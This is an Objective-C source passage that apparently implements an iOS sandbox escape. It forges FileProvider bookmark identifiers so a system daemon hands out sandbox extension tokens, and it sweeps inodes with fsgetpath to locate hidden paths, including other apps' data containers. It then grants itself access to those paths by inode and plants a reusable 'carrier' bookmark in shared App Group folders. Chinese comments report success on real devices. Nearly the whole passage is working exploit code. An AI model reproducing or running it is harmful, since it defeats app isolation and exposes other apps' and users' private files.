            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// Resolve and report which URL came back - the whole point of the swap tests is WHICH
/// path the daemon hands back, not merely whether it succeeded.


/// Swap one `fp:` identifier's item component, keeping everything else - including the
/// 32-byte base64 prefix - byte for byte.


static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    // 任一成分缺失就不拼串：拼出 "fp:/(null)/..." 继续跑只会把问题推迟到解析阶段。
    if (blob.length == 0 || provider.length == 0 || domain == nil || item.length == 0)
        return nil;
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - fsgetpath

#include <sys/syscall.h>
#include <sys/mount.h>

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// fsgetpath(buf, buflen, fsid*, objid) -> length, or -1/errno.
static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

#pragma mark - inode sweep as a capability

static NSArray<NSDictionary *> *gSweep = nil;

static NSLock *SweepLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSArray<NSDictionary *> *SweepSnapshot(void) {
    NSLock *lock = SweepLock();
    [lock lock];
    NSArray<NSDictionary *> *snapshot = gSweep;
    [lock unlock];
    return snapshot;
}

NSDictionary *hd_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"tried": @0, @"resolved": @0, @"hidden": @0, @"elapsed": @0,
                  @"categories": @[], @"paths": @[] };
    fsid_t fsid = sfs.f_fsid;
    NSString *ourContainer = [[[NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject]
        stringByDeletingLastPathComponent] copy];

    NSMutableArray<NSDictionary *> *paths = [NSMutableArray array];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0, hidden = 0;
    char buf[PATH_MAX];

    // name -> @[total, hidden, NSMutableArray samples]
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    void (^bump)(NSString *, BOOL, NSString *) = ^(NSString *cat, BOOL isHidden, NSString *p) {
        NSMutableArray *c = cats[cat];
        if (!c) { c = [NSMutableArray arrayWithObjects:@0, @0, [NSMutableArray array], nil]; cats[cat] = c; }
        c[0] = @([c[0] unsignedLongLongValue] + 1);
        if (isHidden) {
            c[1] = @([c[1] unsignedLongLongValue] + 1);
            NSMutableArray *samples = c[2];
            if (samples.count < 8) [samples addObject:p];
        }
    };

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p) continue;
        struct stat st;
        BOOL accessible = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (!accessible) hidden++;

        NSString *cat;
        if (ourContainer.length && [p hasPrefix:ourContainer]) {
            cat = @"our own container";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/Application/"]) {
            cat = @"other apps' data containers";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Shared/AppGroup/"]) {
            cat = @"app groups";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/PluginKitPlugin/"]) {
            cat = @"app extensions";
        } else if ([p hasPrefix:@"/private/var/mobile/Library/"]) {
            cat = @"user Library";
        } else if ([p hasPrefix:@"/private/var/mobile/Media/"]) {
            cat = @"user Media";
        } else {
            cat = @"other";
        }
        bump(cat, !accessible, p);

        [paths addObject:@{ @"ino": @(ino), @"path": p, @"accessible": @(accessible) }];
    }

    NSMutableArray *catsOut = [NSMutableArray array];
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        [catsOut addObject:@{ @"name": k, @"total": c[0], @"hidden": c[1], @"samples": c[2] }];
    }

    double el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %llu tried, %llu resolved, %llu hidden, %.2fs", tried, resolved, hidden, el);
    for (NSDictionary *c in catsOut)
        L(@"   %-32s total %@  hidden %@", [c[@"name"] UTF8String], c[@"total"], c[@"hidden"]);

    NSArray<NSDictionary *> *completed = [paths copy];
    NSLock *lock = SweepLock();
    [lock lock];
    gSweep = completed;
    [lock unlock];

    return @{ @"tried": @(tried), @"resolved": @(resolved), @"hidden": @(hidden),
              @"elapsed": @(el), @"categories": catsOut, @"paths": completed };
}

/// 外部导入的真载体（hd_import_carrier 装入）。27.3 真机实证：自造骨架会被
/// daemon 拒，唯一硬通货是有真权限的 App 写出的真载体书签——参考探测正是
/// 启动时从共享位置读现成载体才 3/3 全通。导入后优先于一切本地候选。
static NSData *gImportedCarrierBM = nil;
static NSString *gImportedCarrierBlob = nil;
static NSString *gImportedCarrierDomain = nil;

/// A carrier bookmark plus the two identifier components we must reuse verbatim: the
/// prefix (ignored by the daemon but structurally required) and a REAL domain UUID.
static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain) {
    // 候选零（外部导入，最高优先）：本会话导入的真载体立即生效；冷启动的
    // 落盘载体在下面 once 块里读回，同样排在所有本地候选之前。
    if (gImportedCarrierBM) {
        if (outBM) *outBM = gImportedCarrierBM;
        if (outBlob) *outBlob = gImportedCarrierBlob;
        if (outDomain) *outDomain = gImportedCarrierDomain;
        return YES;
    }
    static NSData *bm; static NSString *blob, *dom;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        // 候选零点（落盘导入）：上次会话导入过的真载体原样读回，优先于本地自造。
        NSString *impPath = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/ImportedCarrier.bookmark"];
        NSData *imp = [NSData dataWithContentsOfFile:impPath];
        if (imp.length) {
            NSData *irec = BMRecordForEither(imp, 0x2070);
            if (irec) {
                NSString *iblob = nil, *idom = nil;
                BMExtractBlobDomain(irec, &iblob, &idom);
                if (iblob.length) {
                    bm = imp; blob = iblob; dom = idom;
                    L(@"carrier: imported file loaded (%lu B, blob %lu chars, domain %@)",
                      (unsigned long)imp.length, (unsigned long)blob.length, dom);
                } else {
                    L(@"carrier: imported file present but 0x2070 has no usable blob");
                }
            } else {
                L(@"carrier: imported file present but no 0x2070 record");
            }
        }
        // 候选零〇（照 HotBox 配方原样复刻）：启动时从 App Group 共享位置读现成
        // 载体。HotBox 27.3 真机 3/3 的第一行就是「启动时读到载体：/private/var/
        // mobile/Containers/Shared/AppGroup/<UUID>/File Provider Storage」——
        // 它的 HBCarrier.bookmark 存在那里，谁先跑通谁落盘，后来者直接捡现成的。
        if (!bm) {
            NSString *agRoot = @"/private/var/mobile/Containers/Shared/AppGroup";
            NSFileManager *fm = [NSFileManager defaultManager];
            NSArray *kids = [fm contentsOfDirectoryAtPath:agRoot error:nil];
            for (NSString *kid in kids) {
                NSString *cp = [NSString stringWithFormat:@"%@/%@/File Provider Storage/HBCarrier.bookmark", agRoot, kid];
                NSData *cb = [NSData dataWithContentsOfFile:cp];
                if (!cb.length) continue;
                NSData *crec = BMRecordForEither(cb, 0x2070);
                if (crec) {
                    NSString *cblob = nil, *cdom = nil;
                    BMExtractBlobDomain(crec, &cblob, &cdom);
                    if (cblob.length == 0) continue;
                    bm = cb; blob = cblob; dom = cdom;
                    L(@"carrier: shared carrier loaded from %@ (%lu B, blob %lu chars, domain %@)",
                      cp, (unsigned long)cb.length, (unsigned long)blob.length, dom);
                    break;
                }
            }
            if (!bm) L(@"carrier: no shared carrier in App Group (visible containers: %lu)",
                       (unsigned long)kids.count);
        }

        NSString *mobileDocs = @"/private/var/mobile/Library/Mobile Documents";
        NSString *cloudDocs = [mobileDocs stringByAppendingString:@"/com~apple~CloudDocs"];
        NSString *e = nil;

        // 候选一（照参考实现）：直接给 CloudDocs 造书签，解析 0x2070。
        NSData *b = BookmarkFor(cloudDocs, &e);
        NSData *rec = b.length ? BMRecordForEither(b, 0x2070) : nil;
        if (rec) {
            NSString *rb = nil, *rd = nil;
            BMExtractBlobDomain(rec, &rb, &rd);
            if (rb.length) {
                blob = rb; dom = rd;
                bm = b;
                L(@"carrier: CloudDocs bookmark (%lu B, blob %lu chars)",
                  (unsigned long)b.length, (unsigned long)blob.length);
            }
        } else if (b.length) {
            L(@"carrier: CloudDocs bookmark built but no 0x2070");
        }

        // 候选二（本仓新增，纯本地、不经 daemon）：父目录 Mobile Documents 本身就是
        // 云盘 FileProvider 的挂载根，27.0.x 上它在沙盒里可见、书签本地就能造
        // （真机日志 1204 B），解析 0x2070 也是本地操作。daemon 拒直路不影响这步。
        if (!bm) {
            e = nil;
            NSData *pb = BookmarkFor(mobileDocs, &e);
            NSData *prec = pb.length ? BMRecordForEither(pb, 0x2070) : nil;
            if (prec) {
                NSString *rb = nil, *rd = nil;
                BMExtractBlobDomain(prec, &rb, &rd);
                if (rb.length) {
                    blob = rb; dom = rd;
                    bm = pb;
                    L(@"carrier: Mobile Documents bookmark (%lu B, blob %lu chars)",
                      (unsigned long)pb.length, (unsigned long)blob.length);
                }
            } else {
                L(@"carrier: Mobile Documents bookmark %@, 0x2070 %@",
                  pb.length ? @"built" : @"failed", @"absent");
            }
        }

        // 候选三（照参考实现兜底）：领父目录权限后再试 CloudDocs。这一步要过 daemon，
        // 包名与签名不符时第一条消息就被拒（4097/INTERRUPTED），仅作兜底。
        if (!bm) {
            L(@"carrier: no local bookmark, granting the parent first (needs the daemon)");
            hd_grant(mobileDocs);
            e = nil;
            NSData *b2 = BookmarkFor(cloudDocs, &e);
            NSData *rec2 = b2.length ? BMRecordForEither(b2, 0x2070) : nil;
            if (rec2) {
                NSString *rb = nil, *rd = nil;
                BMExtractBlobDomain(rec2, &rb, &rd);
                if (rb.length) {
                    blob = rb; dom = rd;
                    bm = b2;
                }
            }
        }

        // 候选四（照 HotBox 的 adoptSelfCarrier）：自己容器永远在沙盒里可见，
        // 给它造真书签。照参考探测 adoptSelfCarrier 的口径：书签造出来就收，
        // 0x2070/fpid 只影响日志——fpid 解析不出 blob 时探测会原样 resolve。
        if (!bm) {
            NSString *home = NSHomeDirectory();
            NSData *selfBm = BookmarkFor(home, nil);
            if (selfBm.length) {
                NSData *srec = BMRecordForEither(selfBm, 0x2070);
                NSString *rb = nil, *rd = nil;
                BMExtractBlobDomain(srec, &rb, &rd);
                if (rb.length) {
                    blob = rb; dom = rd;
                    bm = selfBm;
                    L(@"carrier: self carrier from own container (%lu B, 0x2070 %@, blob %lu chars, domain %@)",
                      (unsigned long)selfBm.length, srec ? @"present" : @"absent",
                      (unsigned long)blob.length, dom);
                } else {
                    L(@"carrier: self carrier bookmark has no usable blob, skipped");
                }
            } else {
                L(@"carrier: self carrier unavailable (bookmark failed)");
            }
        }

        // 候选五（旧兜底，保留）：真载体拿不到才用假 blob 硬塞 0x2070。
        // 27.3 真机实证 daemon 会拒假 blob，仅作最后手段。
        if (!bm) {
            NSString *home = NSHomeDirectory();
            NSString *ownDomain = home.lastPathComponent;
            NSData *base = BookmarkFor(mobileDocs, nil) ?: BookmarkFor(home, nil);
            if (base.length && ownDomain.length == 36) {
                NSString *fakeBlob = @"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
                NSString *fakeFpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@",
                                      fakeBlob, @"com.apple.FileProvider.LocalStorage",
                                      ownDomain, @"carrier"];
                NSString *er = nil;
                NSData *forged = RebuildWithKey(base, 0x2070,
                                                [fakeFpid dataUsingEncoding:NSUTF8StringEncoding],
                                                0x0101, NO, &er);
                if (forged) {
                    bm = forged; blob = fakeBlob; dom = ownDomain;
                    L(@"carrier: forged from a local bookmark (domain %@, no real carrier)", ownDomain);
                } else {
                    L(@"carrier: forge failed: %@", er ?: @"?");
                }
            } else {
                L(@"carrier: no base bookmark / own domain (home %@)", home);
            }
        }

        // 落盘（照 HotBox 的 storeCarrierBookmark）：拿到真载体后原样写进本进程
        // 可写的 App Group 容器（File Provider Storage/HBCarrier.bookmark），下次
        // 启动直接捡现成的，不再依赖自签。写不进就算了，不影响本次使用。
        if (bm) {
            NSString *agRoot = @"/private/var/mobile/Containers/Shared/AppGroup";
            NSFileManager *fm = [NSFileManager defaultManager];
            for (NSString *kid in [fm contentsOfDirectoryAtPath:agRoot error:nil]) {
                NSString *dir = [NSString stringWithFormat:@"%@/%@/File Provider Storage", agRoot, kid];
                if (![fm fileExistsAtPath:dir]) continue;
                NSString *dst = [dir stringByAppendingPathComponent:@"HBCarrier.bookmark"];
                if ([fm fileExistsAtPath:dst]) break; // 已有现成载体，不覆盖
                if ([bm writeToFile:dst atomically:YES])
                    L(@"carrier: stored to %@", dst);
                break;
            }
        }
    });
    if (!bm) return NO;
    if (outBM) *outBM = bm;
    if (outBlob) *outBlob = blob;
    if (outDomain) *outDomain = dom;
    return YES;
}


static NSDictionary *ProbeProviderDomainTimeout(NSString *prov, NSString *domOverride,
                                                NSString *item, NSTimeInterval timeout) {
    ReconnectIfLost();
    NSData *bm; NSString *blob, *dom;
    if (!FPCarrier(&bm, &blob, &dom))
        return @{ @"provider": prov, @"state": @"error", @"error": @"no carrier bookmark" };
    // nil means "reuse the carrier domain"; an empty string is a real empty
    // domain and must serialize as `provider//item`. The old length check made
    // every intended empty-domain probe silently reuse CloudDocs' UUID.
    if (domOverride != nil) dom = domOverride;
    NSData *forged;
    if (blob.length == 0) {
        // 载体 0x2070 的 fpid 解析不出 blob（系统版本格式变了）：照参考探测的
        // 精神不硬造 fpid，原样拿载体书签去 resolve——至少载体自己的 provider
        // 能通；别的 provider 这条路报 absent/error 属正常降级。
        L(@"probe: carrier fpid unparseable, resolving the raw carrier as-is");
        forged = bm;
    } else {
        NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
        NSString *er = nil;
        forged = RebuildWithKey(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                0x0101, NO, &er);
        if (!forged)
            return @{ @"provider": prov, @"state": @"error", @"error": er ?: @"rebuild failed" };
    }
    NSString *u = nil, *err = nil; NSData *sc = nil;
    if (!ResolveOnceTimeout(forged, &u, &sc, &err, timeout)) {
        // -2001 no such provider; -2014 invalid provider; -1005 answered without item.
        // Timeouts and unrelated errors are not evidence that a provider is absent.
        BOOL registered = [err containsString:@"-1005"];
        BOOL absent = [err containsString:@"-2001"] || [err containsString:@"-2014"];
        NSString *state = registered ? @"registered" : absent ? @"absent" : @"error";
        return @{ @"provider": prov, @"state": state, @"error": err ?: @"?" };
    }
    ConsumeScope(sc);
    NSString *real = NormalizedPrivatePath(u);
    long entries = -1;
    DIR *d = opendir(real.fileSystemRepresentation);
    if (d) {
        entries = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
            entries++;
        }
        closedir(d);
    }
    return @{ @"provider": prov, @"state": @"granted", @"path": real, @"url": u ?: @"",
              @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
              @"writable": @(access(real.fileSystemRepresentation, W_OK) == 0),
              @"entries": @(entries), @"item": item };
}

static NSDictionary *ProbeProviderDomain(NSString *prov, NSString *domOverride, NSString *item) {
    return ProbeProviderDomainTimeout(prov, domOverride, item, 8);
}

#pragma mark - granting by inode, and the whole-volume browser

/// path -> inode, built from the sweep. fsgetpath names paths the sandbox hides, so this
/// map covers targets we cannot `stat` and therefore cannot bookmark by path at all.
static NSDictionary<NSString *, NSNumber *> *gInoOf = nil;

static NSDictionary<NSString *, NSNumber *> *BuildInoMap(void) {
    // Built exactly once from one completed sweep snapshot. dispatch_once blocks the
    // second caller until the immutable map is fully published.
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSArray<NSDictionary *> *paths = SweepSnapshot();
        if (!paths.count) paths = hd_inode_sweep(1200000, 10)[@"paths"];
        NSMutableDictionary *m = [NSMutableDictionary dictionary];
        for (NSDictionary *en in paths) {
            NSString *p = en[@"path"];
            if (!p) continue;
            m[p] = en[@"ino"];
            // fsgetpath reports /private/var/...; callers often hold the /var/... spelling.
            if ([p hasPrefix:@"/private"]) m[[p substringFromIndex:8]] = en[@"ino"];
            else m[[@"/private" stringByAppendingString:p]] = en[@"ino"];
        }
        gInoOf = [m copy];
        L(@"inode map: %lu paths", (unsigned long)gInoOf.count);
    });
    return gInoOf;
}

/// Grant a path through the LocalStorage provider's `fid=<inode>` item namespace rather
/// than through a path bookmark. Works on paths that cannot be stat'd, which is the whole
/// point: those cannot be bookmarked by path at all.
static unsigned long long ResolveInodeByWalk(NSString *path);

NSDictionary *hd_fid_grant(NSString *path) {
    ReconnectIfLost();
    if (!gProxy) hd_connect();
    // 照参考实现：lstat 优先（快且准），拿不到才查 inode 表，最后按目录逐级走。
    // 旧顺序先 BuildInoMap()，首次会触发最长 10 秒的全盘扫描，白白拖慢常规路径。
    unsigned long long inode = 0;
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0) {
        inode = st.st_ino;
    } else {
        NSNumber *known = BuildInoMap()[path];
        if (known) inode = known.unsignedLongLongValue;
    }
    if (!inode) inode = ResolveInodeByWalk(path);
    if (!inode)
        return @{ @"ok": @NO, @"path": path, @"stage": @"no-inode",
                  @"detail": @"the sweep never named this path, so its inode is unknown" };
    NSNumber *ino = @(inode);
    NSDictionary *r = ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                                          [NSString stringWithFormat:@"fid=%@", ino]);
    BOOL ok = [r[@"state"] isEqualToString:@"granted"];
    return @{ @"ok": @(ok), @"path": path, @"ino": ino,
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"writable": r[@"writable"] ?: @NO,
              @"entries": r[@"entries"] ?: @(-1),
              @"stage": ok ? @"done" : @"refused", @"detail": r[@"error"] ?: @"" };
}

/// Grant one inode through the LocalStorage fid= namespace. On success the scope is
/// consumed inside ProbeProviderDomain, so the path is openable process-wide afterwards.
static NSDictionary *GrantFid(unsigned long long ino) {
    return ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                               [NSString stringWithFormat:@"fid=%llu", ino]);
}

static unsigned long long ResolveInodeByWalk(NSString *path) {
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSNumber *known = map[path];
    if (known) return known.unsignedLongLongValue;

    NSArray<NSString *> *comps = path.pathComponents;   // "/","private","var","mobile",...
    NSString *anchor = nil; unsigned long long anchorIno = 0; NSUInteger anchorIdx = 0;

    // Deepest ancestor already in the sweep map.
    for (NSInteger i = (NSInteger)comps.count - 1; i >= 1; i--) {
        NSString *a = [NSString pathWithComponents:
                       [comps subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *n = map[a];
        if (n) { anchor = a; anchorIno = n.unsignedLongLongValue; anchorIdx = (NSUInteger)i; break; }
    }
    // Bootstrap from the Data-volume home if nothing above the leaf was swept.
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path hasPrefix:boot]) continue;
            for (unsigned long long i = 1; i <= 512; i++) {
                NSDictionary *r = GrantFid(i);
                if ([r[@"state"] isEqualToString:@"granted"] && [r[@"path"] isEqualToString:boot]) {
                    anchor = boot; anchorIno = i; anchorIdx = boot.pathComponents.count; break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) return 0;

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSString *want = comps[i];
        if (![GrantFid(curIno)[@"state"] isEqualToString:@"granted"]) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) return 0;
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
        // Deliberately not caching into gInoOf: after BuildInoMap publishes it, the map is
        // read concurrently by hd_fid_grant on other tasks, and writing it
        // here would be a mutation-during-read abort. Re-walking a shared parent is cheap.
    }
    return curIno;
}


#pragma mark - bookmark diagnostics

/// Helper: collect every TOC key and its record bytes from a bookmark.
static NSDictionary<NSNumber *, NSArray *> *BMAllKeys(NSData *bm) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok || hdr < 16 || hdr > bm.length) return out;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t key = BMRead32(bm, e, &ok);
            (void)BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            uint32_t type = 0;
            NSData *rec = BMRecordFor(bm, key, &type);
            if (rec) out[@(key)] = @[@(type), rec];
        }
        tocOff = next;
    }
    return out;
}

#pragma mark - reply bookmark, wrapper, and error shape

static id ErrorValueDescription(id value) {
    if (!value) return [NSNull null];
    if ([value isKindOfClass:NSURL.class]) return [value path] ?: [value absoluteString];
    if ([value isKindOfClass:NSData.class])
        return [NSString stringWithFormat:@"<NSData %lu bytes>", (unsigned long)[value length]];
    if ([value isKindOfClass:NSString.class] || [value isKindOfClass:NSNumber.class]) return value;
    if ([value isKindOfClass:NSError.class])
        return [NSString stringWithFormat:@"NSError %@ %ld", [value domain], (long)[value code]];
    NSString *description = [[value description] ?: @"<nil>" copy];
    return description.length <= 1000 ? description : [description substringToIndex:1000];
}

static NSArray<NSDictionary *> *ErrorChain(NSError *error) {
    NSMutableArray<NSDictionary *> *chain = [NSMutableArray array];
    NSError *current = error;
    for (NSUInteger depth = 0; current && depth < 8; depth++) {
        NSMutableDictionary *info = [NSMutableDictionary dictionary];
        for (id key in current.userInfo) {
            id value = current.userInfo[key];
            info[[key description]] = [key isEqual:NSUnderlyingErrorKey]
                ? ErrorValueDescription(value) : ErrorValueDescription(value);
        }
        [chain addObject:@{
            @"domain": current.domain,
            @"code": @(current.code),
            @"userInfo": info,
        }];
        current = current.userInfo[NSUnderlyingErrorKey];
        if (![current isKindOfClass:NSError.class]) break;
    }
    return chain;
}

static NSArray<NSString *> *BookmarkKeySummary(NSData *bm) {
    NSDictionary<NSNumber *, NSArray *> *keys = BMAllKeys(bm);
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSNumber *key in [keys.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
        NSArray *record = keys[key];
        [out addObject:[NSString stringWithFormat:@"0x%04x/0x%04x/%lu",
            key.unsignedIntValue, [record[0] unsignedIntValue],
            (unsigned long)[record[1] length]]];
    }
    return out;
}

static NSDictionary *ReplyShapeResolveWithReplyTimeout(NSData *bm, NSString *label, NSData **outReply,
                                                        NSTimeInterval timeout, BOOL releaseScopes) {
    if (!bm.length) return @{ @"label": label, @"state": @"no-bookmark" };
    __block id wrapper = nil;
    __block NSData *reply = nil;
    __block NSError *replyError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        wrapper = w;
        reply = b;
        replyError = e;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0)
        return @{ @"label": label, @"state": @"timeout" };

    NSData *scope = nil, *promiseScope = nil, *originalScope = nil;
    NSString *url = nil, *promiseURL = nil, *originalURL = nil;
    id originalWrapper = nil;
    @try {
        scope = [wrapper valueForKey:@"scope"];
        url = [[wrapper valueForKey:@"url"] path];
        promiseScope = [wrapper valueForKey:@"promiseScope"];
        promiseURL = [[wrapper valueForKey:@"promiseURL"] path];
        originalWrapper = [wrapper valueForKey:@"originalDocumentURLWrapper"];
        originalScope = [originalWrapper valueForKey:@"scope"];
        originalURL = [[originalWrapper valueForKey:@"url"] path];
    } @catch (NSException *ex) {
        return @{ @"label": label, @"state": @"kvc-error", @"error": ex.reason };
    }

    NSData *replyFPIDData = BMRecordFor(reply, 0x2070, NULL);
    NSString *replyFPID = replyFPIDData.length
        ? [[NSString alloc] initWithData:replyFPIDData encoding:NSUTF8StringEncoding] : nil;
    NSData *inputFPIDData = BMRecordFor(bm, 0x2070, NULL);
    NSString *inputFPID = inputFPIDData.length
        ? [[NSString alloc] initWithData:inputFPIDData encoding:NSUTF8StringEncoding] : nil;
    char magic[5] = {0};
    if (reply.length >= 4) [reply getBytes:magic range:NSMakeRange(0, 4)];

    NSMutableDictionary *row = [NSMutableDictionary dictionaryWithDictionary:@{
        @"label": label,
        @"state": wrapper ? @"wrapper" : @"refused",
        @"error": replyError.localizedDescription ?: @"",
        @"errorChain": ErrorChain(replyError),
        @"wrapperClass": wrapper ? NSStringFromClass([wrapper class]) : @"",
        @"url": NormalizedPrivatePath(url),
        @"tokenClass": TokenClass(scope),
        @"tokenBytes": @(scope.length),
        @"tokenPreview": TokenPreview(scope),
        @"promiseURL": NormalizedPrivatePath(promiseURL),
        @"promiseBytes": @(promiseScope.length),
        @"originalURL": NormalizedPrivatePath(originalURL),
        @"originalBytes": @(originalScope.length),
        @"inputBytes": @(bm.length),
        @"inputFPID": inputFPID ?: @"",
        @"inputKeys": BookmarkKeySummary(bm),
        @"replyBytes": @(reply.length),
        @"replyPresent": @(reply != nil),
        @"replyEqualsInput": @([reply isEqualToData:bm]),
        @"replyMagic": reply.length >= 4 ? @(magic) : @"",
        @"replyFPID": replyFPID ?: @"",
        @"replyRootFlagBytes": @(BMRecordFor(reply, 0x2030, NULL).length),
        @"replyNestedVolumeBytes": @(BMRecordFor(reply, 0x2040, NULL).length),
        @"replyKeys": BookmarkKeySummary(reply),
    }];
    if (outReply) *outReply = reply;
    int releaseErrors = 0;
    if (scope.length) {
        int64_t handle = ConsumeScope(scope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (promiseScope.length) {
        int64_t handle = ConsumeScope(promiseScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (originalScope.length) {
        int64_t handle = ConsumeScope(originalScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
